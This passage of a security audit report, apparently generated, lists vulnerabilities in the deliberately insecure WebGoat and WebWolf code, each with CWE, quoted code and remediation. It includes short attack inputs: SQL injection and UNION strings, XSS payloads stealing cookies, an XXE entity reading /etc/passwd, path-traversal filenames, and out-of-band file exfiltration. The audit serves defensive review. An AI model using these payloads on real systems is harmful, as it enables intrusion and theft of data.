- **Explanation**: The user-controlled request parameters `name` and `auth_tan` (bound via `@RequestParam` on the `/SqlInjection/attack8` endpoint) are concatenated directly into the SQL statement and executed with `Statement.executeQuery()`. An attacker can bypass authentication by submitting `name=' OR '1'='1' --` (or `name=' OR 1=1 --`), or exfiltrate arbitrary data from any table via UNION attacks (e.g., `name=' UNION SELECT ... FROM user_data --`). Impact: full confidentiality/integrity compromise of the database accessible to the application's DB user.

### [MEDIUM] Reflected XSS through unescaped database output in HTML table
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:118`
- **CWE**: CWE-79
- **Evidence**:
```java
for (int i = 1; i < (numColumns + 1); i++) {
  table.append("<td>" + results.getString(i) + "</td>");
}
```
- **Explanation**: Values read from the `ResultSet` are concatenated into an HTML string without HTML encoding and returned in the `AttackResult` output, which is rendered by the client. Because the query itself is injectable (see above), an attacker can inject arbitrary HTML/JavaScript via a UNION-injected payload (e.g., `name=' UNION SELECT '<script>...</script>', ... --`), which then executes in the browser of anyone viewing the lesson result (stored/reflected XSS depending on data persistence). Column names at line 110 are likewise unescaped.

### [MEDIUM] Verbatim SQL exception messages returned to the user
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:87-90`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (SQLException e) {
  return failed(this)
      .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
      .build();
}
```
- **Explanation**: The raw `SQLException` message (and any exception message from the outer catch at lines 93-97) is echoed back to the user without sanitization. This leaks internal details such as table names, column definitions, and the underlying DBMS (e.g., HSQLDB/MySQL syntax in error text), which materially assists attackers in crafting UNION/stacked injection payloads. Additionally, since `e.getMessage()` is attacker-influenced (it can contain parts of the injected payload) and is placed into HTML output unescaped, this is also a reflected XSS vector.
- Note: the same pattern repeats at lines 93-97.

### [LOW] Weak sanitization in audit log enables potential log tampering
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:131-142`
- **CWE**: CWE-89
- **Evidence**:
```java
public static void log(Connection connection, String action) {
  action = action.replace('\'', '"');
  ...
  String logQuery =
      "INSERT INTO access_log (time, action) VALUES ('" + time + "', '" + action + "')";
  try {
    Statement statement = connection.createStatement(TYPE_SCROLL_SENSITIVE, CONCUR_UPDATABLE);
    statement.executeUpdate(logQuery);
```
- **Explanation**: The audit-log query is built by string concatenation from user-influenced input and only single quotes are neutralized by replacing them with double quotes. This particular replacement blocks the classic quote-breakout, but the pattern is fragile: any character that carries special meaning in a non-default SQL mode (e.g., backslash escaping when `NO_BACKSLASH_ESCAPES` is disabled in MySQL) or a future change to the query structure reintroduces second-order SQL injection into `access_log`. The log statement should use a `PreparedStatement` with parameter binding.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

### [HIGH] SQL Injection via string concatenation
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50-55` (executed at line 65)
- **CWE**: CWE-89
- **Evidence**:
```java
String queryInjection =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
statement.execute(queryInjection);
```
- **Explanation**: The HTTP request parameters `name` and `auth_tan` (bound via `@PostMapping("/SqlInjection/attack9")`) are concatenated directly into the SQL statement without any parameterization or sanitization. An attacker can terminate the string literal and append arbitrary SQL — e.g., `name = ' OR 1=1 --` to bypass the authentication-TAN check and read/modify any employee record. Because the connection allows updatable result sets and auto-commit is disabled before execution, injected `UPDATE`/`INSERT`/`DELETE` statements executed through the same connection are committed, enabling full tampering with the database table and bypass of the application's intended access control on salary data. The fix is a `PreparedStatement` with bound parameters.

### [MEDIUM] Reflected XSS via unescaped database error message
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:85-88`
- **CWE**: CWE-79
- **Evidence**:
```java
} catch (SQLException e) {
  return failed(this)
      .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
      .build();
}
```
- **Explanation**: The raw `SQLException` message is concatenated into HTML markup returned in the HTTP response without output encoding. Since the failing query is built from attacker-controlled input (`name`, `auth_tan`), a crafted payload can cause the database error message to embed the attacker's text (e.g., a truncated query echoing `<script>`/`<img onerror=...>` payloads back into the message). The response is rendered by the browser as lesson output, executing attacker JavaScript in the victim's session context — enabling session hijacking or actions on behalf of the logged-in user. Use contextual output encoding or return error codes/messages without echoing raw exception content.

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

### [HIGH] Insecure Deserialization of Untrusted XML via XStream (CVE-2013-7285 pattern)
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```
XStream xstream = new XStream();
...
contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The controller passes attacker-controlled request input (`payload` from `@RequestParam`) directly into `xstream.fromXML()` without configuring XStream's security framework (e.g., `XStream.addPermission()`/`allowTypes()`). With default (permissive) setup, an attacker can supply a crafted XML document instantiating arbitrary classes on the classpath, achieving remote code execution — the exact vulnerability class demonstrated by CVE-2013-7285 (referenced in the comment on lines 49–50). The sanitization on lines 34–40 only strips whitespace/formatting characters and provides no protection against dynamic proxy/`EventHandler`-style gadget payloads. Impact: arbitrary command execution on the server. The lesson itself is a deliberately vulnerable teaching example, but the deserialization flaw is real and exploitable within the deployed application.

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [HIGH] Reflected XSS via unsanitized user input rendered in response output
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```
cart.append("<p>We have charged credit card:" + field1 + "<br />");
...
return success(this)
    .feedback("xss-reflected-5a-success-console")
    .output(cart.toString())
    .build();
```
- **Explanation**: The attacker-controlled request parameter `field1` (bound at line 49) is concatenated directly into an HTML string (`cart`) without any output encoding or sanitization, and that string is returned verbatim to the client via `AttackResult.output(...)` (lines 79, 84, 89). The only "validation" is the `XSS_PATTERN` check at line 74, which does not sanitize the input — it merely matches a specific `<script>alert(...)...</script>` shape to grade the lesson, and the input is embedded in the response regardless of whether the check passes or fails. An attacker can submit `field1` such as `<img src=x onerror=alert(document.cookie)>` or `<script>alert(1)</script>` (with any payload not limited to the grading pattern), and the payload will be reflected into the HTTP response and executed in the victim's browser under the WebGoat origin, enabling session/cookie theft, keylogging, or defacement of the response. Because the endpoint is a `@GetMapping` with no CSRF token requirement, an attacker can trigger exploitation simply by luring a victim to a crafted URL.

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

### [HIGH] XML External Entity (XXE) injection in comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:79`
- **CWE**: CWE-611
- **Evidence**:
```
Comment comment = comments.parseXml(commentStr, false);
if (fileContentsForUser.contains(comment.getText())) {
  comment.setText("Nice try, you need to send the file to WebWolf");
}
comments.addComment(comment, user, false);
```
- **Explanation**: The raw, attacker-controlled request body (`commentStr`, bound via `@RequestBody String commentStr` with `consumes = ALL_VALUE`) is passed directly to XML parsing without the request being restricted to a safe content type or the XML being sanitized. This endpoint is the "blind XXE" lesson: the parser must still resolve external entities/DTD references (only inline DTDs are disallowed via the flag, while external entity resolution remains enabled), which allows an attacker to submit a comment containing a reference to an external DTD hosted on an attacker-controlled server (e.g., WebWolf). The external DTD then reads the per-user secret file (created at `webGoatHomeDirectory/XXE/<user>/secret.txt` in `createSecretFileWithRandomContents`) and exfiltrates its contents out-of-band to the attacker's server via a parameter-entity HTTP request. Impact: arbitrary local file read from the server (including OS files such as `/etc/passwd` or application configuration files) and SSRF-style internal requests, since entity resolution is performed by the server-side XML parser. A hardened configuration (`FEATURE_SECURE_PROCESSING`, disallow-doctype-decl, disallow external general/parameter entities) is required to remediate; alternatively, accept only JSON input instead of arbitrary XML.

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XML External Entity (XXE) injection in XML parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:68-83`
- **CWE**: CWE-611
- **Evidence**:
```java
    // TODO fix me disabled for now.
    if (securityEnabled) {
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
    }

    var xsr = xif.createXMLStreamReader(new StringReader(xml));

    var unmarshaller = jc.createUnmarshaller();
    return (Comment) unmarshaller.unmarshal(xsr);
```
- **Explanation**: The hardening of the `XMLInputFactory` (disabling external DTDs and schemas) is applied only when `securityEnabled` is `true`, and the in-code comment ("fix me disabled for now") confirms the safe path is not the default. When `securityEnabled` is `false`, the factory is created with default settings, which allow processing of external entities and DTDs. Any attacker-supplied XML reaching this method (e.g., a crafted comment posting request) can therefore include entities such as `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` to read local files, perform internal SSRF requests (e.g., against cloud metadata endpoints), or trigger a denial of service via the billion-laughs entity expansion. Impact is arbitrary local file disclosure and SSRF from the application server. The mitigation must be unconditional: always set `ACCESS_EXTERNAL_DTD` and `ACCESS_EXTERNAL_SCHEMA` to empty (and additionally disable DTD support with `xif.setProperty(XMLInputFactory.SUPPORT_DTD, false)`), regardless of the flag.

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [HIGH] XML External Entity (XXE) Injection
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:60`
- **CWE**: CWE-611
- **Evidence**:
```java
if (null != contentType && contentType.contains(MediaType.APPLICATION_XML_VALUE)) {
    try {
      Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts an attacker-controlled, attacker-supplied XML body (the raw request body is passed straight to `parseXml`), and the `false` flag passed as the second argument disables the safe-parsing mode, i.e. external entities/DTDs are processed. An attacker can submit an XML document containing a malicious DOCTYPE, e.g. `<!DOCTYPE comment [<!ENTITY xxe SYSTEM "file:///">]>` (or an http:// URL), and have the entity resolved during parsing. Since the resolved content ends up in the `Comment` that is stored and rendered back, the attacker can exfiltrate arbitrary local files (e.g. `/etc/passwd`, application configuration with credentials), perform SSRF against internal services, and — depending on the underlying parser — potentially execute code via file upload/XXE techniques. The check on line 58 only verifies the Content-Type header contains `application/xml`, which is fully attacker-controlled, so no validation prevents the attack.

### [LOW] Reflected Stack Trace / Verbose Error Disclosure
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:66-67`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception e) {
  String error = ExceptionUtils.getStackTrace(e);
  attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
}
```
- **Explanation**: Any exception raised while parsing the attacker-supplied XML is caught and its full stack trace is placed verbatim into the response output. This leaks internal implementation details — class names, library versions, file system paths, and any exception messages that may embed resolved entity contents — which is useful for reconnaissance when crafting the XXE payload and for fingerprinting the application and its dependencies for other attacks.

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [HIGH] XML External Entity (XXE) Injection
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```java
var comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts arbitrary user-supplied XML (`@RequestBody String commentStr`, `consumes = ALL_VALUE`) and passes it to `comments.parseXml(commentStr, false)`. The `false` flag disables the secure processing mode (i.e., DTDs/external entities are permitted), which is confirmed by the lesson design itself: `checkSolution()` checks whether the parsed comment text contains filesystem directory names (`usr`, `etc`, `var`, `Windows`, `Program Files`, ...), and the `/xxe/sampledtd` endpoint serves a DTD that reads `file:...` contents and exfiltrates them to an external URL via `http://.../landing?text=%file;`. An attacker can POST a crafted XML document with an external entity or parameter entity to `POST /xxe/simple` to read arbitrary local files (e.g., `/etc/passwd`, application secrets), perform SSRF against internal hosts, or exfiltrate file contents to an attacker-controlled server. Impact: local file disclosure and server-side request forgery on the host running the application.

### [LOW] Stack Trace Disclosure in Error Response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:59-62`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception e) {
  error = ExceptionUtils.getStackTrace(e);
}
return failed(this).output(error).build();
```
- **Explanation**: Any exception thrown while parsing the user-supplied XML is caught and the full Java stack trace is returned in the HTTP response body (`failed(this).output(error)`). An attacker can send malformed or hostile XML to trigger exceptions and receive internal implementation details in return — class names, library versions, file system paths, and potentially file contents embedded in exception messages (e.g., from `FileNotFoundException` when probing `file:` URIs during XXE exploitation). This information leakage facilitates further attacks against the application and its environment.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [HIGH] Path traversal in file upload via attacker-controlled filename
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22
- **Evidence**:
```java
var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
Files.deleteIfExists(destinationFile);
Files.copy(is, destinationFile);
```
- **Explanation**: `multipartFile.getOriginalFilename()` is fully controlled by the client and is never sanitized. `Path.resolve()` does not constrain the resolved path to the base directory, so a filename such as `../../../../etc/passwd` or `../../../some-service/config.properties` escapes the per-user directory `new File(fileLocation, username)`. An authenticated attacker can therefore write arbitrary content to any path writable by the application process (and also delete arbitrary files via `Files.deleteIfExists`), which can lead to overwriting configuration files, planted payloads, or remote code execution depending on what the process can write. The filename should be reduced to its base name (e.g., `Paths.get(filename).getFileName()`) and validated, and the final path should be checked to start with the intended directory.

### [LOW] Internal file server path disclosed to any caller
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:63-70`
- **CWE**: CWE-200
- **Evidence**:
```java
@RequestMapping(
    path = "/file-server-location",
    consumes = ALL_VALUE,
    produces = MediaType.TEXT_PLAIN_VALUE)
@ResponseBody
public String getFileLocation() {
  return fileLocation;
}
```
- **Explanation**: The endpoint returns the server-side absolute filesystem location configured in `webwolf.fileserver.location` in plain text. This leaks sensitive installation details (directory layout, mount points, operating system hints) to any user who can reach the endpoint, and directly aids exploitation of the path-traversal upload above by confirming the base directory the traversal escapes from. The endpoint should not expose server filesystem paths, or should be restricted to administrators.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [HIGH] Passwords stored and compared without hashing (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:85`
- **CWE**: CWE-261 (Weak Encoding for Password) / CWE-916
- **Evidence**:
```
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: `NoOpPasswordEncoder` performs plain-text password comparison, meaning user passwords are stored in the backing user store unhashed. An attacker who gains read access to the database (e.g., via SQL injection elsewhere or a backup leak) obtains every user's credentials in cleartext, which are likely reused on other systems. Spring Security explicitly marks this encoder as deprecated and for legacy/testing use only. The fix is `BCryptPasswordEncoder` (or Argon2/PBKDF2) and re-hashing stored credentials.

### [MEDIUM] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352 (Cross-Site Request Forgery)
- **Evidence**:
```
.csrf(csrf -> csrf.disable())
```
- **Explanation**: With CSRF protection disabled, any state-changing request (e.g., `POST /files` file uploads, `/requests`, password/profile changes, logout) can be forged by an attacker-hosted page while the victim's session cookie (`WEBWOLFSESSION`) is sent along automatically. Note the logout handler even relies on a custom cookie name, confirming session cookie–based state that an attacker can leverage. Combined with the `permitAll` on `POST /files`, a victim can be silently made to upload attacker-chosen content to the server.

### [MEDIUM] Unauthenticated file upload and file retrieval endpoints
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:44`
- **CWE**: CWE-434 (Unrestricted Upload of File with Dangerous Type) / CWE-862 (Missing Authorization)
- **Evidence**:
```
auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll();
```
(also `GET /fileupload/**`, `/files/**` at lines 37–43)
- **Explanation**: `POST /files` is permitted without authentication, so any anonymous attacker can upload arbitrary files to the server, and `GET /files/**` is likewise `permitAll`, letting anyone enumerate/retrieve uploaded content. This allows abuse of the host as free file storage, exhaustion of disk space (DoS), and potentially serving malicious payloads (phishing/malware hosting) from a trusted domain. If unauthenticated uploads are not an explicit design requirement, these endpoints should require authentication and restrict file types/sizes.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

_No vulnerabilities found._

## src/main/resources/application-webgoat.properties

### [MEDIUM] Actuator env and configprops endpoints exposed over the web
- **File**: `src/main/resources/application-webgoat.properties:82`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```properties
management.health.db.enabled=true
management.endpoint.health.show-details=always
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: The `env` and `configprops` actuator endpoints are exposed over the web on the same port as the application (no separate management port is configured). Any user who can reach the application (e.g., when `WEBGOAT_HOST` is set to `0.0.0.0` in Docker as noted in the comments, or when deployed behind a proxy) can request `/env` and `/configprops` to dump the full runtime configuration, including property values that are not masked by Spring Boot's sanitizer (custom keys not matching `*password*`, `*secret*`, etc.), internal hostnames, ports, database file paths, and OAuth provider details. This is reconnaissance-grade information disclosure that facilitates further attacks.

### [MEDIUM] Stack traces always included in error responses
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```properties
spring.web.error.include-stacktrace=always
```
- **Explanation**: Setting `include-stacktrace=always` makes the server return full Java stack traces in the HTTP response body for every error, regardless of the client's `Accept` header or the request originating from the server side. An attacker can trigger errors (malformed input, invalid parameters, forced exceptions) to harvest internal package names, class paths, framework versions, SQL statements from ORM layers, and file system paths — valuable information for targeting other vulnerabilities, and potentially leaking user-supplied data embedded in exception messages.

### [LOW] Hardcoded default TLS keystore password
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```properties
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
```
- **Explanation**: The TLS keystore password falls back to the hardcoded, well-known value `password` when the `WEBGOAT_KEYSTORE_PASSWORD` environment variable is not set. If the bundled `goatkeystore.pkcs12` keystore is deployed without overriding this variable, anyone can extract the private key from the (publicly known) keystore, enabling impersonation of the server's TLS identity and decryption of recorded traffic. The password is effectively public since the default keystore ships with the application.

### [LOW] TLS disabled by default
- **File**: `src/main/resources/application-webgoat.properties:16`
- **CWE**: CWE-319 (Cleartext Transmission of Sensitive Information)
- **Evidence**:
```properties
server.ssl.enabled=${WEBGOAT_SSLENABLED:false}
```
- **Explanation**: HTTPS is disabled by default, so the application serves traffic — including session cookies and user credentials at login — in cleartext over HTTP. Any network observer between the client and the server can intercept session tokens and credentials. Even though a keystore is configured (lines 12–15), it is not used unless `WEBGOAT_SSLENABLED` is explicitly set to `true`.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [LOW] Hardcoded password in client-side source code
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The password used for authentication is hardcoded in JavaScript delivered to the browser, making it visible to anyone who views the page source or inspects network traffic. Any client-side secret is effectively public, so this credential provides no real protection and can be reused by an attacker to authenticate directly against the `JWT/refresh/login` endpoint.

### [MEDIUM] Session tokens stored in localStorage, exposed to XSS-based token theft
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:13-14`
- **CWE**: CWE-922
- **Evidence**:
```
localStorage.setItem('access_token', response['access_token']);
localStorage.setItem('refresh_token', response['refresh_token']);
```
- **Explanation**: Both the access token and the long-lived refresh token are persisted in `localStorage`, which is accessible to any JavaScript running on the page. A single cross-site scripting vulnerability (or a compromised third-party script) allows an attacker to read `localStorage.getItem('access_token')` and `localStorage.getItem('refresh_token')` and exfiltrate both tokens, enabling full session hijacking that survives page reloads. Tokens should be kept in memory or in `HttpOnly`, `Secure` cookies instead.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [HIGH] DOM XSS via unsanitized HTML injection of server feedback/output
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js`:171-181 (also 156-158)
- **CWE**: CWE-79
- **Evidence**:
```
renderFeedback: function (feedback) {
    var s = this.removeSlashesFromJSON(feedback);
    this.$curFeedback.html(polyglot.t(s) || "");
    this.$curFeedback.show(400)
},
...
renderOutput: function (output) {
    var s = this.removeSlashesFromJSON(output);
    this.$curOutput.html(polyglot.t(s) || "");
    this.$curOutput.show(400)
},
...
onErrorResponse: function (data, b, c) {
    console.error(data);
    if (data.status == 403) {
        this.renderFeedback(data.responseText);
    }
```
- **Explanation**: The AJAX response fields `feedback` and `output` (and the raw `responseText` of error responses) are written directly into the DOM with jQuery's `.html()`, which parses and executes embedded HTML/JavaScript. Any lesson endpoint whose response echoes user-controlled input (which is common, since these fields render attack results) becomes a stored/reflected XSS vector: an attacker who can influence the feedback or output string (e.g., via a crafted attack value submitted to a lesson endpoint, or by inducing a 403 response with attacker-controlled body) achieves JavaScript execution in the victim's session context (session cookies, CSRF tokens, ability to solve/reset lessons as the victim). Additionally, `removeSlashesFromJSON` strips backslash sequences (`\\x` → `x`), actively defeating any backslash-based escaping applied server-side, making bypass of output encoding easier. The correct fix is to insert the values as text (`.text()`) or sanitize them before rendering.

### [MEDIUM] DOM XSS sink in `showTestParam`
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js`:215-217
- **CWE**: CWE-79
- **Evidence**:
```
showTestParam: function (param) {
    this.$el.find('.lesson-content').html('test:' + param);
},
```
- **Explanation**: The `param` argument is concatenated into a string passed to `.html()`, an HTML-parsing sink. Any code path (present or future, e.g., via URL fragment/routing) that passes attacker-controlled data to this method results in arbitrary JavaScript execution in the page context. Even though it appears to be test scaffolding, it exposes a live XSS sink in the shipped view and should use `.text()` or be removed.
